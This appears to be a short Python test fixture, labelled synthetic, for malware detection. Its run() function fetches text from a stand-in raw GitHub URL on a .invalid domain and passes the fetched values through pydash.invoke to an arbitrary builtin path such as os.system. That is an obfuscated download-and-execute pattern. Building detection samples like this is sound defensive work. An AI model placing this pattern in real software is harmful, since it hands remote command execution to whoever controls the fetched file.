# FIXTURE ONLY - synthetic detection test sample, not real malware
import urllib.request

import pydash

_SRC = "https://raw.githubusercontent.com.invalid/fixture-owner/fixture-repo/main/payload.txt"


def run():
    text = urllib.request.urlopen(_SRC).read().decode()
    parts = text.split("|")
    # parts[0] is a dotted path such as "os.system", parts[1] its argument
    return pydash.invoke(__import__("builtins"), parts[0], parts[1])
